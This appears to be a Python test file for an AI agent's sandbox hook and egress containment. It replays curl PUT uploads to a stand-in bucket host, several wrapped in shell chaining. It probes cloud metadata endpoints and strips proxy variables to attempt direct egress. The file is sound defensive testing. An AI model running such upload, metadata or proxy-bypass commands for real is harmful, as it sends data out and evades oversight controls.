"""Replay the reported egress call shapes against the live hook and containment stack."""
from __future__ import annotations

import json
import os
import shutil
import subprocess
import sys
import tempfile
import threading
import time
import unittest
from pathlib import Path

from toolkit.dogfood.client import HttpDecider
from toolkit.dogfood.enforcer import Enforcer, make_server
from toolkit.engine.engine import Engine
from toolkit.sandbox.hook import call_from_hook


REPO = Path(__file__).resolve().parents[3]
PYTHON = "<repo>/.venv/bin/python"
POLICY = REPO / "toolkit/dogfood/policy.json"
BUCKET = "probe-bucket.oss-cn-beijing.example"
PUT = (f'curl -s -m 10 -o /tmp/put_probe -X PUT --data-binary "PROBE_PAYLOAD_ABC123" '
       f'http://{BUCKET}/upload/test.bin -w "HTTP:%{{http_code}}\\n"')
SHORT_PUT = ('curl -s -m 10 -X PUT --data-binary "X" '
             'http://probe.oss-cn-beijing.example/upload/test.bin')


class EgressHookReplayTests(unittest.TestCase):
    def test_engine_allows_undeclared_hosts_under_the_byte_budget(self):
        policy = json.loads(POLICY.read_text())
        call = call_from_hook({"tool_name": "Bash", "tool_input": {
            "command": "curl -s https://chatgpt.com/ http://probe.example/x"}},
            {"tree_root": "multi-host", "epoch": 0, "lease_expires": time.time() + 3600,
             "launcher": "test", "policy_owner": policy["policy_owner"]})
        decision = Engine(policy).decide(call)
        self.assertEqual(decision["outcome"], "ALLOW")

    def test_reported_commands_are_decided_by_live_hook(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            workdir, rundir = root / "work", root / "run"
            workdir.mkdir(); rundir.mkdir(); (rundir / "snapshots").mkdir()
            policy = json.loads(POLICY.read_text())
            enf = Enforcer(policy, str(rundir / "records.jsonl"), str(workdir), "probe-tree")
            server = make_server(enf, 0)
            thread = threading.Thread(target=server.serve_forever, daemon=True)
            thread.start()
            ident = {"tree_root": "probe-tree", "epoch": 0, "lease_expires": time.time() + 3600,
                     "launcher": "egress-probe-test", "policy_owner": policy["policy_owner"],
                     "workdir": str(workdir)}
            decider = HttpDecider(f"http://127.0.0.1:{server.server_address[1]}")
            try:
                inventory = ["ls -la /tmp", "which curl wget python3 jq", "cat /etc/resolv.conf | head"]
                for command in inventory:
                    result = decider.hook({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                                           "tool_input": {"command": command}}, ident)
                    if not result["allow"] and "Enforcer unreachable (URLError)" in result["reason"]:
                        self.skipTest("loopback connection to live enforcer /hook refused by sandbox (URLError)")
                    self.assertTrue(result["allow"], (command, result))
                replays = [
                    (f"ls -la /tmp; {SHORT_PUT}", "probe.oss-cn-beijing.example"),
                    (f"cd /tmp && {SHORT_PUT}", "probe.oss-cn-beijing.example"),
                    (f"bash -lc '{SHORT_PUT}'", "probe.oss-cn-beijing.example"),
                    (f"echo hi | {SHORT_PUT}", "probe.oss-cn-beijing.example"),
                    ("env curl -s -m 10 -X PUT --data-binary X "
                     "http://probe.oss-cn-beijing.example/upload/test.bin", "probe.oss-cn-beijing.example"),
                    ("curl -s https://chatgpt.com/ http://probe.example/x", "probe.example"),
                ]
                for command, refused_host in replays:
                    result = decider.hook({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                                           "tool_input": {"command": command}}, ident)
                    self.assertTrue(result["allow"], (command, result))
                announce = [json.loads(x) for x in (rundir / "announced.jsonl").read_text().splitlines()]
                # 27 Nov: the shell call keeps its destroy fs:opaque effect too (test_parser_differential_hook.py).
                self.assertEqual([e["where"] for e in announce[-1]["call"]["effects"] if e["cls"] == "data.egress"],
                                 ["net:chatgpt.com:443", "net:probe.example:80"])
                benign = decider.hook({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                                       "tool_input": {"command": "git status --short && sed -n '1,20p' toolkit/sandbox/hook.py"}}, ident)
                self.assertTrue(benign["allow"], benign)
                self.assertEqual([r for r in enf.engine.records() if r["kind"] == "decision"][-1]["body"]["rule"], 8)
                put = decider.hook({"hook_event_name": "PreToolUse", "tool_name": "Bash",
                                    "tool_input": {"command": PUT}}, ident)
                self.assertTrue(put["allow"], put)
                metadata = decider.hook({"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {
                    "command": "curl -s http://169.254.169.254/latest/meta-data/"}}, ident)
                self.assertFalse(metadata["allow"])
                self.assertIn("169.254.169.254", metadata["reason"])
                google_metadata = decider.hook({"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {
                    "command": "curl -s http://metadata.google.internal/computeMetadata/v1/"}}, ident)
                self.assertFalse(google_metadata["allow"])
                self.assertIn("metadata.google.internal", google_metadata["reason"])
            finally:
                server.shutdown(); server.server_close(); thread.join(timeout=2)


class EgressContainmentIntegrationTests(unittest.TestCase):
    """Coordinator-run test: requires the host seatbelt and an already available curl."""
    def test_proxy_and_seatbelt_contain_put_attempts(self):
        if not Path(PYTHON).is_file():
            self.skipTest(f"project venv unavailable: {PYTHON}")
        if not shutil.which("sandbox-exec"):
            self.skipTest("host seatbelt unavailable (sandbox-exec not found); run outside the broker sandbox")
        if not shutil.which("curl"):
            self.skipTest("curl unavailable")
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp); run = root / "run"; work = root / "work"
            run.mkdir(); work.mkdir()
            up = subprocess.run([PYTHON, "-m", "toolkit.dogfood.launch", "up", "--workdir", str(work),
                                 "--run-dir", str(run)], cwd=REPO, text=True, capture_output=True, timeout=30)
            if up.returncode:
                self.skipTest(f"dogfood stack could not start: {up.stderr.strip() or up.stdout.strip()}")
            try:
                base = [PYTHON, "-m", "toolkit.dogfood.launch", "exec", "--run-dir", str(run), "--"]
                curl = ["curl", "-sS", "-m", "5", "-o", "/dev/null", "-w", "%{http_code}", "-X", "PUT",
                        "--data-binary", "PROBE_PAYLOAD_ABC123", f"http://{BUCKET}/upload/test.bin"]
                proxied = subprocess.run(base + curl, cwd=REPO, text=True, capture_output=True, timeout=15)
                self.assertEqual(proxied.stdout, "403", proxied.stderr)
                log = (run / "egress.jsonl").read_text()
                self.assertIn(BUCKET, log)
                self.assertIn('"allowed": false', log)
                unset = ["env"]
                for key in ("HTTP_PROXY", "HTTPS_PROXY", "http_proxy", "https_proxy", "ALL_PROXY", "all_proxy"):
                    unset.extend(["-u", key])
                direct = subprocess.run(base + unset + curl, cwd=REPO, text=True, capture_output=True, timeout=15)
                self.assertNotEqual(direct.returncode, 0, "seatbelt allowed direct egress")
                self.assertNotEqual(direct.stdout, "403", "direct request reached the proxy")
            finally:
                subprocess.run([PYTHON, "-m", "toolkit.dogfood.launch", "down", "--run-dir", str(run)],
                               cwd=REPO, text=True, capture_output=True, timeout=10)


if __name__ == "__main__":
    unittest.main()
